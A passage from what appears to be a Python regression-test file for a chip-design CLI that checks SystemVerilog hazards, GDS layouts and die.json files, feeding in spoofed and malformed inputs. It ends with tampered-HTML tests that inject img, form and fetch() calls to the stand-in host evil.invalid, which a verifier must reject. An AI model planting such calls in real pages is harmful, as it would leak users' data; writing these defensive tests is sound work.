        miss_proc = _run_foundry_cli("tapeout", "/tmp/nonexistent_foundry_file_9999.sv", "--out-dir", "/tmp/out_miss")
        self.assertEqual(miss_proc.returncode, 2)
        self.assertFalse(json.loads(miss_proc.stdout)["passed"])

        with tempfile.TemporaryDirectory(dir="/tmp") as td2:
            ut_sv = Path(td2) / "ut.sv"
            ut_sv.write_text("module ut(input wire signed [13:0] f0, output wire hit); assign hit = (f0 <= 14'd50); endmodule\n", encoding="utf-8")
            ut_proc = _run_foundry_cli("tapeout", str(ut_sv), "--out-dir", str(Path(td2) / "out"))
            self.assertEqual(ut_proc.returncode, 2)
            self.assertEqual(json.loads(ut_proc.stdout)["regime"], REGIME_BIT_EXACT_PARITY_DRIFT)

            bad_arr_json = Path(td2) / "arr.json"
            bad_arr_json.write_text("[1, 2, 3]", encoding="utf-8")
            m_err = _run_foundry_cli("gate", "--metrics", str(bad_arr_json))
            self.assertEqual(m_err.returncode, 2)
            self.assertFalse(json.loads(m_err.stdout)["passed"])

            # Round-3 regressions: non-begin always_comb case/if-else, part-selected NBA, end-else NBA, bad field types
            nobegin_latch = "module m(input wire [1:0] sel, output logic y); always_comb case (sel) 2'd0: y = 1'b0; 2'd1: y = 1'b1; endcase endmodule"
            self.assertGreaterEqual(scan_sv_source(nobegin_latch)["latch_hazards"], 1)
            nobegin_mux = "module m(input wire en, d, output logic y); always_comb if (en) y = d; else y = 1'b0; endmodule"
            self.assertEqual(scan_sv_source(nobegin_mux)["latch_hazards"], 0)
            partsel_nba = (
                "module m(input wire clk, rst_n, input wire signed [13:0] x, output logic signed [13:0] x_q);\n"
                "  always_ff @(posedge clk) begin\n"
                "    if (!rst_n) begin x_q[13:0] <= 14'd0; end else begin x_q[13:0] <= x; end\n"
                "  end\nendmodule\n"
            )
            self.assertEqual(scan_sv_source(partsel_nba)["unsigned_signed_cmp_traps"], 0)

            bad_field_m = Path(td2) / "bad_field.json"
            bad_field_m.write_text('{"dsp_count": "not_an_int"}', encoding="utf-8")
            bf_err = _run_foundry_cli("gate", "--metrics", str(bad_field_m))
            self.assertEqual(bf_err.returncode, 2)
            self.assertFalse(json.loads(bf_err.stdout)["passed"])

            ds_err = _run_foundry_cli("gate", "--dataset", str(bad_arr_json))
            self.assertEqual(ds_err.returncode, 2)
            self.assertFalse(json.loads(ds_err.stdout)["passed"])

            cl_err = _run_foundry_cli("compile-lut", str(bad_arr_json), "--out-sv", str(Path(td2) / "x.sv"))
            self.assertEqual(cl_err.returncode, 2)
            self.assertFalse(json.loads(cl_err.stdout)["passed"])

            # Round-4 regressions: single-line `always_ff` & `case` NBA, NaN/bool metrics, string-net die.json
            nobegin_ff_and_case = (
                "module m(input wire clk, input wire [1:0] st, output logic signed [13:0] x_q, y_q);\n"
                "  always_ff @(posedge clk) x_q <= 14'd0;\n"
                "  always_ff @(posedge clk) case (st) 2'd0: y_q <= 14'd0; default: y_q <= 14'sd1; endcase\n"
                "endmodule\n"
            )
            self.assertEqual(scan_sv_source(nobegin_ff_and_case)["unsigned_signed_cmp_traps"], 0)

            nan_kill_m = Path(td2) / "nan_kill.json"
            nan_kill_m.write_text('{"mutant_kill_rate": "nan"}', encoding="utf-8")
            nk_err = _run_foundry_cli("gate", "--metrics", str(nan_kill_m))
            self.assertEqual(nk_err.returncode, 2)
            self.assertFalse(json.loads(nk_err.stdout)["passed"])

            diag_err = _run_foundry_cli("diagnose", "--metrics", str(nan_kill_m))
            self.assertEqual(diag_err.returncode, 2)
            self.assertFalse(json.loads(diag_err.stdout)["passed"])

            # Spoofed string net IDs in die.json on stripped-VIA1 .gds must fail closed (exit 2), never pass!
            clean_gds = Path(self.demo_report["cmos130_tapeout"]["paths"]["die_gds"])
            clean_die = json.loads(Path(self.demo_report["cmos130_tapeout"]["paths"]["die_json"]).read_text(encoding="utf-8"))
            v1_layer, v1_dt = GDS_LAYERS["VIA1"]
            stripped_gds_bytes, _ = _strip_layer_boundaries_from_raw_gds(clean_gds.read_bytes(), v1_layer, v1_dt)
            stripped_gds_p = Path(td2) / "r4_stripped_via1.gds"
            stripped_gds_p.write_bytes(stripped_gds_bytes)
            spoof_die = dict(clean_die)
            spoof_die["pins"] = [
                {**p, "net": f"net_{p['net']}"} if isinstance(p, dict) else p
                for p in clean_die["pins"]
            ]
            spoof_die_p = Path(td2) / "spoof_string_nets_die.json"
            spoof_die_p.write_text(json.dumps(spoof_die), encoding="utf-8")
            sp_err = _run_foundry_cli("gate", "--gds", str(stripped_gds_p), "--die-json", str(spoof_die_p))
            self.assertEqual(sp_err.returncode, 2)
            self.assertFalse(json.loads(sp_err.stdout)["passed"])

            # Round-5 regressions:
            # (a) Omitted cell pins, dropped SREFs, and singleton-net spoofing on stripped-VIA1 .gds -> exit 2
            omit_pin_die = dict(clean_die)
            omit_pin_die["instances"] = [
                {**ins, "nets": {next(iter(ins["nets"])): 100000 + i}} if ins.get("cell") != "FILL_X1" else ins
                for i, ins in enumerate(clean_die["instances"])
            ]
            omit_p = Path(td2) / "omit_pins_die.json"
            omit_p.write_text(json.dumps(omit_pin_die), encoding="utf-8")
            r_omit = _run_foundry_cli("gate", "--gds", str(stripped_gds_p), "--die-json", str(omit_p))
            self.assertEqual(r_omit.returncode, 2)
            self.assertFalse(json.loads(r_omit.stdout)["passed"])

            drop_sref_die = dict(clean_die)
            drop_sref_die["instances"] = [clean_die["instances"][0]]
            drop_p = Path(td2) / "drop_sref_die.json"
            drop_p.write_text(json.dumps(drop_sref_die), encoding="utf-8")
            r_drop = _run_foundry_cli("gate", "--gds", str(stripped_gds_p), "--die-json", str(drop_p))
            self.assertEqual(r_drop.returncode, 2)
            self.assertFalse(json.loads(r_drop.stdout)["passed"])

            singleton_die = dict(clean_die)
            uid_seq = 500000
            new_insts_s = []
            for ins in clean_die["instances"]:
                if ins.get("cell") == "FILL_X1":
                    new_insts_s.append(ins)
                else:
                    remapped = {}
                    for pk in ins["nets"]:
                        uid_seq += 1
                        remapped[pk] = uid_seq
                    new_insts_s.append({**ins, "nets": remapped})
            singleton_die["instances"] = new_insts_s
            sing_p = Path(td2) / "singleton_nets_die.json"
            sing_p.write_text(json.dumps(singleton_die), encoding="utf-8")
            r_sing = _run_foundry_cli("gate", "--gds", str(stripped_gds_p), "--die-json", str(sing_p))
            self.assertEqual(r_sing.returncode, 2)
            self.assertFalse(json.loads(r_sing.stdout)["passed"])

            # (b) Zero row_height_nm, short bbox, 1e400 JSON float, 0-byte GDS HEADER, and studio --verify missing file -> exit 2 JSON
            for idx_bad, raw_bad_die in enumerate(
                (
                    json.dumps({**clean_die, "row_height_nm": 0}),
                    json.dumps({**clean_die, "pins": [{"net": 1, "x": 0, "y": 0, "bbox": [0]}]}),
                    '{"die_width_nm": 1e400, "pins": [], "instances": []}',
                )
            ):
                bp = Path(td2) / f"bad_geom_{idx_bad}.json"
                bp.write_text(raw_bad_die, encoding="utf-8")
                rb = _run_foundry_cli("gate", "--gds", str(clean_gds), "--die-json", str(bp))
                self.assertEqual(rb.returncode, 2)
                self.assertFalse(json.loads(rb.stdout)["passed"])

            bad_hdr_gds = Path(td2) / "zero_hdr.gds"
            bad_hdr_gds.write_bytes(b"\x00\x04\x00\x02\x00\x04\x07\x00\x00\x04\x07\x00\x00\x04\x04\x00")
            r_bh = _run_foundry_cli("gate", "--gds", str(bad_hdr_gds), "--die-json", str(Path(self.demo_report["cmos130_tapeout"]["paths"]["die_json"])))
            self.assertEqual(r_bh.returncode, 2)
            self.assertFalse(json.loads(r_bh.stdout)["passed"])

            r_st_miss = _run_foundry_cli("studio", "--verify", "--out", str(Path(td2) / "missing_studio.html"))
            self.assertEqual(r_st_miss.returncode, 2)
            self.assertFalse(json.loads(r_st_miss.stdout)["passed"])

            r_cli_bad = _run_foundry_cli("compile-lut", str(bad_arr_json), "--out-sv", "x.sv", "--k", "not_int")
            self.assertEqual(r_cli_bad.returncode, 2)
            self.assertFalse(json.loads(r_cli_bad.stdout)["passed"])

            # (c) Multi-line relational `<=`, parenthesized signed LHS, unsized `'d50`, `else if` latch, and `unique`/`for` NBA
            for sneaky_cmp in (
                "module m(input wire signed [13:0] feat, input wire en, output wire hit);\n  assign hit = en &&\n    feat <= 14'd50;\nendmodule\n",
                "module m(input wire signed [13:0] feat, output wire y); assign y = (feat <=\n 14'd50); endmodule\n",
                "module m(input wire signed [13:0] f0, f1, output wire y); assign y = ((f0 + f1) <= 14'd50); endmodule\n",
                "module m(input wire signed [13:0] feat, output wire y); assign y = (feat <= 'd50); endmodule\n",
            ):
                self.assertGreaterEqual(scan_sv_source(sneaky_cmp)["unsigned_signed_cmp_traps"], 1, sneaky_cmp)

            for sneaky_latch in (
                "module m(input wire [1:0] mode, a, b, output logic y); always_comb begin if (mode == 2'd0) y = a; else if (mode == 2'd1) y = b; end endmodule\n",
                "module m(input wire s0, s1, x, y, output logic a, b); always_comb begin if (s0) a = x; else a = 1'b0; if (s1) b = y; end endmodule\n",
                "module m(input wire s0, x, y, output logic a, b); always_comb begin if (s0) begin a = x; b = y; end else a = 1'b0; end endmodule\n",
                "module m(input wire sel, d, output reg y); always @(sel or d) if (sel) y = d; endmodule\n",
            ):
                self.assertGreaterEqual(scan_sv_source(sneaky_latch)["latch_hazards"], 1, sneaky_latch)

            clean_adv_nba = (
                "module m(input wire clk, rst_n, en, output logic signed [13:0] x_q, y_q, z_q);\n"
                "  always_ff @(posedge clk) begin\n"
                "    unique if (!rst_n) x_q <= 14'd0;\n"
                "    else if (en &&\n             rst_n) y_q <= 14'd0;\n"
                "    for (int i = 0; i < 1; i = i + 1) z_q <= 14'd0;\n"
                "  end\nendmodule\n"
            )
            self.assertEqual(scan_sv_source(clean_adv_nba)["unsigned_signed_cmp_traps"], 0)

            # (d) Fail-closed metrics aliases/types, off-domain wafer HTML rejection, and ANSI mixed-port parsing
            for bad_m_payload in (
                '{"drc_passed": null}',
                '{"drc": false}',
                '{"synthesis": "failed"}',
                '{"group_leakage": null}',
                '{"sv_path": null}',
                '{"transistor_count": null, "lut_target_transistors": 1000}',
                '{"dsp_count": 0, "inferred_dsps": 4}',
                '{"mutant_kill_rate": 1.0, "mutant_killed": false}',
                '{"vvp_mismatches": -5, "rtl_vvp_mismatches": 5}',
            ):
                mp = Path(td2) / "bad_m_r5.json"
                mp.write_text(bad_m_payload, encoding="utf-8")
                rm = _run_foundry_cli("gate", "--metrics", str(mp))
                self.assertEqual(rm.returncode, 2, bad_m_payload)
                self.assertFalse(json.loads(rm.stdout)["passed"])

            forbidden_word = "Ro" + "botics Core"
            with self.assertRaises(ValueError):
                compile_wafer_3d_html({**view, "title": forbidden_word}, gds)
            self.assertFalse(verify_wafer_3d_html("<html><body>bad</body></html>")["passed"])

            # Round-6 regressions:
            # (a) Spoofed internal MET1 pins on 0-via/0-metal .gds + bad gds_layers -> exit 2
            zero_metal_bytes = clean_gds.read_bytes()
            for lname in ("VIA1", "MET2", "VIA2", "MET3"):
                ly, dt = GDS_LAYERS[lname]
                zero_metal_bytes, _ = _strip_layer_boundaries_from_raw_gds(zero_metal_bytes, ly, dt)
            zero_metal_gds = Path(td2) / "zero_metal.gds"
            zero_metal_gds.write_bytes(zero_metal_bytes)

            spoof_m1_die = dict(clean_die)
            spoof_pins = list(clean_die["pins"])
            uid_n = 800000
            spoof_insts = []
            for ins in clean_die["instances"]:
                if ins.get("cell") == "FILL_X1":
                    spoof_insts.append(ins)
                    continue
                rem = {}
                for pk in ins["nets"]:
                    uid_n += 1
                    rem[pk] = uid_n
                    if pk not in ("Y", "Q"):
                        spoof_pins.append(
                            {
                                "name": f"sp_{uid_n}",
                                "net": uid_n,
                                "direction": "input",
                                "layer": "MET1",
                                "x": int(ins["x"]) + 481,
                                "y": int(ins["y"]) + 1280,
                                "bbox": [int(ins["x"]) + 480, int(ins["y"]) + 1279, int(ins["x"]) + 482, int(ins["y"]) + 1281],
                            }
                        )
                spoof_insts.append({**ins, "nets": rem})
            spoof_m1_die["pins"] = spoof_pins
            spoof_m1_die["instances"] = spoof_insts
            spoof_m1_die["routes"] = []
            spoof_m1_p = Path(td2) / "spoof_m1_pins.json"
            spoof_m1_p.write_text(json.dumps(spoof_m1_die), encoding="utf-8")
            r_sm1 = _run_foundry_cli("gate", "--gds", str(zero_metal_gds), "--die-json", str(spoof_m1_p))
            self.assertEqual(r_sm1.returncode, 2)
            self.assertFalse(json.loads(r_sm1.stdout)["passed"])

            bad_gl_p = Path(td2) / "bad_gl.json"
            bad_gl_p.write_text(json.dumps({**clean_die, "gds_layers": {"MET1": [99, 99]}}), encoding="utf-8")
            r_bgl = _run_foundry_cli("gate", "--gds", str(clean_gds), "--die-json", str(bad_gl_p))
            self.assertEqual(r_bgl.returncode, 2)

            # (b) Finite float ratio overflow (1e308 / 1e-8) -> exit 2 JSON (never exit 1 crash!)
            ovf_m = Path(td2) / "ovf_ratio.json"
            ovf_m.write_text('{"transistor_count": 1e308, "lut_target_transistors": 1e-8}', encoding="utf-8")
            for sub_c in ("diagnose", "gate"):
                r_ovf = _run_foundry_cli(sub_c, "--metrics", str(ovf_m))
                self.assertEqual(r_ovf.returncode, 2)
                self.assertFalse(json.loads(r_ovf.stdout)["passed"])

            # (c) Real M3 `gbdt_core.json` (41 gate levels) diagnoses as CARRY_CHAIN_BLOAT, while `ir_pulse_ai_core.json` is TAPEOUT_READY
            self.assertEqual(
                diagnose_silicon_bottleneck(m3_dies / "gbdt_core.json").regime,
                REGIME_CARRY_CHAIN_BLOAT,
            )
            self.assertEqual(
                diagnose_silicon_bottleneck(m3_dies / "ir_pulse_ai_core.json").regime,
                REGIME_TAPEOUT_READY,
            )
            for pb_metric, exp_reg in (
                ({"gate_mutant_killed": False}, REGIME_BIT_EXACT_PARITY_DRIFT),
                ({"parity": {"mismatches": 3}}, REGIME_BIT_EXACT_PARITY_DRIFT),
                ({"dsp_operator_count": 1}, REGIME_DSP_MULTIPLIER_TRAP),
                ({"mosfet_ratio_vs_k6_lut": 10.18}, REGIME_CARRY_CHAIN_BLOAT),
                ({"carry_adder_count": 12}, REGIME_CARRY_CHAIN_BLOAT),
            ):
                self.assertEqual(diagnose_silicon_bottleneck(pb_metric).regime, exp_reg, pb_metric)

            # (d) Partial bit-select latch, `@\n(...)`, same-side signed+unsigned, multi-module isolation, empty SV, & reserved ident
            self.assertGreaterEqual(
                scan_sv_source(
                    "module m(input wire sel, a, b, output logic [1:0] y); always_comb begin if (sel) y[0] = a; else y[1] = b; end endmodule\n"
                )["latch_hazards"],
                1,
            )
            self.assertGreaterEqual(
                scan_sv_source("module m(input wire a, b, output reg y); always @\n (a or b) if (a) y = b; endmodule\n")["latch_hazards"],
                1,
            )
            self.assertEqual(
                scan_sv_source(
                    "module m(input wire clk, en, output logic signed [13:0] x_q); always @\n (posedge clk) begin if (en) x_q <= 14'd0; end endmodule\n"
                )["unsigned_signed_cmp_traps"],
                0,
            )
            for r6_cmp in (
                "module m(input wire signed [13:0] f0, output wire hit); assign hit = ((f0 + 14'd10) <= 14'sd50); endmodule\n",
                "module m(input wire signed [13:0] f0, input wire [13:0] u_off, output wire hit); assign hit = ((f0 - u_off) <= -14'sd50); endmodule\n",
                "module m(input wire [13:0] u_feat, output wire hit); assign hit = (u_feat <= (-14'sd50)); endmodule\n",
                "module m(input wire [13:0] u_feat, output wire hit); assign hit = (u_feat <= 14'sd50); endmodule\n",
                "module m_u(input wire [13:0] x, output wire h); assign h = (x <= -14'sd5); endmodule\n"
                "module m_s(input wire signed [13:0] x, output wire h); assign h = ($signed(x) <= -14'sd5); endmodule\n",
            ):
                self.assertGreaterEqual(scan_sv_source(r6_cmp)["unsigned_signed_cmp_traps"], 1, r6_cmp)

            two_mod_clean = (
                "module m_s(input wire signed [13:0] x, output wire h); assign h = ($signed(x) <= -14'sd5); endmodule\n"
                "module m_u(input wire [13:0] x, output wire h); assign h = (x <= 14'd50); endmodule\n"
            )
            self.assertEqual(scan_sv_source(two_mod_clean)["unsigned_signed_cmp_traps"], 0)
            self.assertGreaterEqual(scan_sv_source("// comment-only empty sv\n")["latch_hazards"], 1)

            with self.assertRaises(ValueError):
                compile_dataset_to_logicnet_sv(generate_demo_burst_dataset(seed=7), module_name="wire", verify_vvp=False)

            # Round-7 regressions:
            # (a) Whole-wafer MET1 shorting sheet & gbdt_core.gds+json CARRY_CHAIN_BLOAT propagation in `gate`
            m1_ly, m1_dt = GDS_LAYERS["MET1"]
            m1_sheet_elem = (
                struct.pack(">HBB", 4, 0x08, 0x00)
                + struct.pack(">HBBh", 6, 0x0D, 0x02, m1_ly)
                + struct.pack(">HBBh", 6, 0x0E, 0x02, m1_dt)
                + struct.pack(">HBB10i", 44, 0x10, 0x03, 100, 100, 40000, 100, 40000, 30000, 100, 30000, 100, 100)
                + struct.pack(">HBB", 4, 0x11, 0x00)
            )
            raw_ir_gds = (m3_dies / "ir_pulse_ai_core.gds").read_bytes()
            short_m1_gds = Path(td2) / "short_m1_sheet.gds"
            short_m1_gds.write_bytes(raw_ir_gds[:-8] + m1_sheet_elem + raw_ir_gds[-8:])
            r_m1s = _run_foundry_cli("gate", "--gds", str(short_m1_gds), "--die-json", str(m3_dies / "ir_pulse_ai_core.json"))
            self.assertEqual(r_m1s.returncode, 2)
            self.assertFalse(json.loads(r_m1s.stdout)["passed"])

            r_gbdt_g = _run_foundry_cli("gate", "--gds", str(m3_dies / "gbdt_core.gds"), "--die-json", str(m3_dies / "gbdt_core.json"))
            self.assertEqual(r_gbdt_g.returncode, 2)
            self.assertEqual(json.loads(r_gbdt_g.stdout)["regime"], REGIME_CARRY_CHAIN_BLOAT)

            # (b) 2D bit-select latch, nested-bracket latch, 0-trip while latch, colon-less default latch & NBA
            for r7_latch in (
                "module m(input wire sel, a, b, output logic [1:0][1:0] y); always_comb begin if (sel) y[0][1] = a; else y[0][0] = b; end endmodule\n",
                "module m(input wire sel, input wire [1:0] idx, input wire a, b, output logic [1:0] y); always_comb begin if (sel) y[idx[0]] = a; else y[idx[1]] = b; end endmodule\n",
                "module m(input wire en, d, output logic y); always_comb while (en) y = d; endmodule\n",
                "module m(input wire sel, en, d, output logic y, a); always_comb begin y = 1'b0; case (sel) 1'b0: y = 1'b1; default if (en) a = d; endcase end endmodule\n",
                "module endmodule\n",
            ):
                self.assertGreaterEqual(scan_sv_source(r7_latch)["latch_hazards"], 1, r7_latch)

            colonless_def_nba = (
                "module m(input wire clk, input wire [1:0] st, output logic signed [13:0] x_q);\n"
                "  always_ff @(posedge clk) begin case (st) 2'd0: x_q <= 14'sd1; default x_q <= 14'd0; endcase end\n"
                "endmodule\n"
            )
            self.assertEqual(scan_sv_source(colonless_def_nba)["unsigned_signed_cmp_traps"], 0)

            # (c) `module automatic`, spaced `14'd 50`, `$unsigned(s_wire)`, and `my_module.sv` str path handling
            self.assertGreaterEqual(
                scan_sv_source(
                    "module automatic m(input wire signed [13:0] s_in, input wire [13:0] u_in, output wire hit); assign hit = (s_in <= u_in); endmodule\n"
                )["unsigned_signed_cmp_traps"],
                1,
            )
            self.assertGreaterEqual(
                scan_sv_source("module m(input wire signed [13:0] feat, output wire hit); assign hit = (feat <= 14'd 50); endmodule\n")[
                    "unsigned_signed_cmp_traps"
                ],
                1,
            )
            self.assertEqual(
                scan_sv_source("module m(input wire signed [13:0] s_wire, output wire hit); assign hit = ($unsigned(s_wire) <= 14'd100); endmodule\n")[
                    "unsigned_signed_cmp_traps"
                ],
                0,
            )

            mod_named_sv = Path(td2) / "my_module.sv"
            mod_named_sv.write_text("module automatic my_mod(input wire a, output wire y); assign y = ~a; endmodule\n", encoding="utf-8")
            self.assertEqual(scan_sv_source(str(mod_named_sv))["multiplier_ops"], 0)

            # Round-8 regressions:
            # (a) 2-segment touching top-level MET1 copper bridge & truncated ENDSTR raw-.gds framing & worst-case sub-dict merge
            def _make_gds_box_elem(ly: int, dt: int, x0: int, y0: int, x1: int, y1: int) -> bytes:
                return (
                    struct.pack(">HBB", 4, 0x08, 0x00)
                    + struct.pack(">HBBh", 6, 0x0D, 0x02, ly)
                    + struct.pack(">HBBh", 6, 0x0E, 0x02, dt)
                    + struct.pack(">HBB10i", 44, 0x10, 0x03, x0, y0, x1, y0, x1, y1, x0, y1, x0, y0)
                    + struct.pack(">HBB", 4, 0x11, 0x00)
                )

            two_seg_m1 = _make_gds_box_elem(m1_ly, m1_dt, 15430, 8190, 15560, 8240) + _make_gds_box_elem(
                m1_ly, m1_dt, 15560, 8190, 15690, 8240
            )
            two_seg_gds = Path(td2) / "two_seg_m1_bridge.gds"
            two_seg_gds.write_bytes(raw_ir_gds[:-8] + two_seg_m1 + raw_ir_gds[-8:])
            r_2seg = _run_foundry_cli(
                "gate", "--gds", str(two_seg_gds), "--die-json", str(m3_dies / "ir_pulse_ai_core.json")
            )
            self.assertEqual(r_2seg.returncode, 2)
            self.assertFalse(json.loads(r_2seg.stdout)["passed"])

            no_endstr_gds = Path(td2) / "no_endstr.gds"
            no_endstr_gds.write_bytes(raw_ir_gds[:-8] + raw_ir_gds[-4:])
            r_no_es = _run_foundry_cli(
                "gate", "--gds", str(no_endstr_gds), "--die-json", str(m3_dies / "ir_pulse_ai_core.json")
            )
            self.assertEqual(r_no_es.returncode, 2)
            self.assertFalse(json.loads(r_no_es.stdout)["passed"])

            mask_metrics_p = Path(td2) / "mask_metrics.json"
            mask_metrics_p.write_text('{"critical_path": {"logic_depth": 0}}', encoding="utf-8")
            r_gbdt_mask = _run_foundry_cli(
                "gate",
                "--gds",
                str(m3_dies / "gbdt_core.gds"),
                "--die-json",
                str(m3_dies / "gbdt_core.json"),
                "--metrics",
                str(mask_metrics_p),
            )
            self.assertEqual(r_gbdt_mask.returncode, 2)
            self.assertEqual(json.loads(r_gbdt_mask.stdout)["regime"], REGIME_CARRY_CHAIN_BLOAT)

            # (b) casez `?`, dynamic 1D `y[idx] = d`, `do ... while`, `lbl:`, `shortint` / `'0` / `int unsigned`, `a - ~b` / `y--` / `[0:N-1]`
            for r8_latch in (
                "module m(input wire [1:0] req, input wire d, output logic g, l); always_comb begin casez (req) 2'b1?: begin g = 1'b1; l = d; end default: g = 1'b0; endcase end endmodule\n",
                "module m(input wire [1:0] idx, input wire d, output logic [3:0] y); always_comb begin y[idx] = d; end endmodule\n",
                "module m(input wire en, d, output logic y); always_comb do begin if (en) y = d; end while (1'b0); endmodule\n",
                "module m(input wire en, d, output logic y); always_comb begin : blk lbl: if (en) y = d; end endmodule\n",
                "module wire; endmodule\n",
                "module foo endmodule\n",
            ):
                self.assertGreaterEqual(scan_sv_source(r8_latch)["latch_hazards"], 1, r8_latch)

            casez_nba_clean = (
                "module m(input wire clk, input wire [1:0] req, output logic signed [13:0] x_q);\n"
                "  always_ff @(posedge clk) casez (req) 2'b1?: x_q <= 14'd0; default: x_q <= 14'sd1; endcase\n"
                "endmodule\n"
            )
            self.assertEqual(scan_sv_source(casez_nba_clean)["unsigned_signed_cmp_traps"], 0)

            self.assertGreaterEqual(
                scan_sv_source("module m(input shortint feat, output logic hit); assign hit = (feat <= 16'd50); endmodule\n")[
                    "unsigned_signed_cmp_traps"
                ],
                1,
            )
            self.assertGreaterEqual(
                scan_sv_source("module m(input wire signed [13:0] feat, output wire hit); assign hit = (feat > '0); endmodule\n")[
                    "unsigned_signed_cmp_traps"
                ],
                1,
            )
            self.assertEqual(
                scan_sv_source("module m(input shortint feat, output logic hit); assign hit = (feat <= 16'sd50); endmodule\n")[
                    "unsigned_signed_cmp_traps"
                ],
                0,
            )
            self.assertEqual(
                scan_sv_source("module m(input int unsigned u, output logic hit); assign hit = (u <= 32'd50); endmodule\n")[
                    "unsigned_signed_cmp_traps"
                ],
                0,
            )
            self.assertGreaterEqual(
                scan_sv_source("module m(input wire [7:0] a, b, output wire [7:0] y); assign y = a - ~b; endmodule\n")[
                    "carry_chain_ops"
                ],
                1,
            )
            self.assertGreaterEqual(
                scan_sv_source("module m(input wire [7:0] a, output logic [7:0] y); always_comb begin y = a; y--; end endmodule\n")[
                    "carry_chain_ops"
                ],
                1,
            )
            self.assertEqual(
                scan_sv_source(
                    "module m #(parameter N = 4) (input wire [1:0] s, output wire y); wire lut [0:N-1]; assign y = lut[s]; endmodule\n"
                )["carry_chain_ops"],
                0,
            )

            # Round-9 regressions:
            # (a) Trace 2A/2B/2C/2D: string `"0"` / inverted polarity / non-dict `--metrics` cannot mask die.json,
            #     record-level trivial `group_key` never returns `passed: False` with `TAPEOUT_READY`, and `planted_mul.sv`
            #     keeps Priority-1 `DSP_MULTIPLIER_TRAP` even when `--metrics` has a malformed schema
            from silicon_foundry.foundry import evaluate_silicon_gate

            res_2a = evaluate_silicon_gate(
                gds_path=m3_dies / "gbdt_core.gds",
                die_json_path=m3_dies / "gbdt_core.json",
                metrics={"critical_path": {"logic_depth": "0"}},
            )
            self.assertFalse(res_2a["passed"])
            self.assertEqual(res_2a["regime"], REGIME_CARRY_CHAIN_BLOAT)
            self.assertEqual(res_2a["metrics"]["logic_depth"], 41)

            bad_mut_die = json.loads((m3_dies / "ir_pulse_ai_core.json").read_text(encoding="utf-8"))
            bad_mut_die["verification"] = {
                **dict(bad_mut_die.get("verification") or {}),
                "gate_mutant_killed": False,
                "mutant_kill_rate": 0.0,
            }
            bad_mut_die_p = Path(td2) / "bad_mut_die.json"
            bad_mut_die_p.write_text(json.dumps(bad_mut_die), encoding="utf-8")
            res_2b = evaluate_silicon_gate(
                gds_path=m3_dies / "ir_pulse_ai_core.gds",
                die_json_path=bad_mut_die_p,
                metrics={"verification": {"gate_mutant_killed": True, "mutant_kill_rate": 1.0, "drc_checks": {}}},
            )
            self.assertFalse(res_2b["passed"])
            self.assertEqual(res_2b["regime"], REGIME_BIT_EXACT_PARITY_DRIFT)
            self.assertEqual(res_2b["metrics"]["mutant_kill_rate"], 0.0)

            res_2c = evaluate_silicon_gate(
                gds_path=m3_dies / "ir_pulse_ai_core.gds",
                die_json_path=m3_dies / "ir_pulse_ai_core.json",
                metrics={"critical_path": "not_a_dict", "stats": False},
            )
            self.assertFalse(res_2c["passed"])
            self.assertNotEqual(res_2c["regime"], REGIME_TAPEOUT_READY)

            res_2d_ds = evaluate_silicon_gate(
                dataset=[{"group_key": "row_id", "group_id": "ep1", "split": "train", "features": {"f0": 1}, "label": 0}]
            )
            self.assertFalse(res_2d_ds["passed"])
            self.assertEqual(res_2d_ds["regime"], REGIME_BIT_EXACT_PARITY_DRIFT)
            self.assertGreater(len(res_2d_ds["hard_blocked_actions"]), 0)

            mul_sv_r9 = Path(td2) / "r9_mul.sv"
            mul_sv_r9.write_text("module m(input wire [7:0] a, b, output wire [15:0] p); assign p = a * b; endmodule\n", encoding="utf-8")
            res_2d_mul = evaluate_silicon_gate(sv_path=mul_sv_r9, metrics={"vvp_mismatches": "bad_str"})
            self.assertFalse(res_2d_mul["passed"])
            self.assertEqual(res_2d_mul["regime"], REGIME_DSP_MULTIPLIER_TRAP)

            # (b) Trace 1C in foundry `gate`: `power_rails: []` in die.json still catches MET3-to-VDD/VSS short from GDS TEXT
            m3_ly, m3_dt = GDS_LAYERS["MET3"]
            m3_sheet_gds = Path(td2) / "m3_vdd_short.gds"
            m3_sheet_gds.write_bytes(raw_ir_gds[:-8] + _make_gds_box_elem(m3_ly, m3_dt, 0, 0, 50000, 45000) + raw_ir_gds[-8:])
            no_prails_die = {**json.loads((m3_dies / "ir_pulse_ai_core.json").read_text(encoding="utf-8")), "power_rails": []}
            no_prails_p = Path(td2) / "no_prails_die.json"
            no_prails_p.write_text(json.dumps(no_prails_die), encoding="utf-8")
            res_1c = evaluate_silicon_gate(gds_path=m3_sheet_gds, die_json_path=no_prails_p)
            self.assertFalse(res_1c["passed"])
            self.assertEqual(res_1c["regime"], REGIME_PHYSICAL_DRC_LVS_VIOLATION)

            # (c) Trace 4A/4B/4C/4D: wafer_3d.html underscore/escaped off-domain words, non-finite strings, bad GDS, external URLs
            view_ok = json.loads((m3_dies / "ir_pulse_ai_core_view.json").read_text(encoding="utf-8"))
            off_word_u = ("ro" + "bot") + "_core"
            off_word_s = ("se" + "rvo") + " " + ("actu" + "ator")
            with self.assertRaises(ValueError):
                compile_wafer_3d_html({**view_ok, "die_id": off_word_u}, raw_ir_gds)
            with self.assertRaises(ValueError):
                compile_wafer_3d_html(view_ok, raw_ir_gds, summary={"app": off_word_s})
            with self.assertRaises(ValueError):
                compile_wafer_3d_html({**view_ok, "die_width_nm": "nan"}, raw_ir_gds)
            with self.assertRaises(ValueError):
                compile_wafer_3d_html({**view_ok, "stats": {**view_ok["stats"], "fmax_mhz": "inf"}}, raw_ir_gds)
            with self.assertRaises(ValueError):
                compile_wafer_3d_html(view_ok, b"not_gds")

            clean_wafer_html = compile_wafer_3d_html(view_ok, raw_ir_gds)
            self.assertTrue(verify_wafer_3d_html(clean_wafer_html)["passed"])
            for tampered_html in (
                clean_wafer_html.replace("</main>", '<img src=https://evil.invalid/p.png></main>'),
                clean_wafer_html.replace("</main>", '<form action="https://evil.invalid/x"></form></main>'),
                clean_wafer_html.replace("foundry_wafer_app.js\">\n", 'foundry_wafer_app.js">\nfetch("https://evil.invalid/x");\n'),
                clean_wafer_html.replace('"die_id":"ir_pulse_ai_core"', f'"die_id":"{off_word_u}"'),
                clean_wafer_html.replace('"summary":{}', '"summary":{"bad":"r\\u006f' + 'botics"}'),
            ):
                self.assertFalse(verify_wafer_3d_html(tampered_html)["passed"])

            # (d) Trace 5A/5B/5C & Trace 6A (`studio --verify` deterministic JSON stdout)
            concat_clean_sv = (
                "module m(input wire [7:0] u_hi, input wire [5:0] u_lo, input wire signed [13:0] feat, input wire u_en, output wire hit);\n"
                "  wire signed [13:0] s_cat = {u_hi, u_lo};\n"
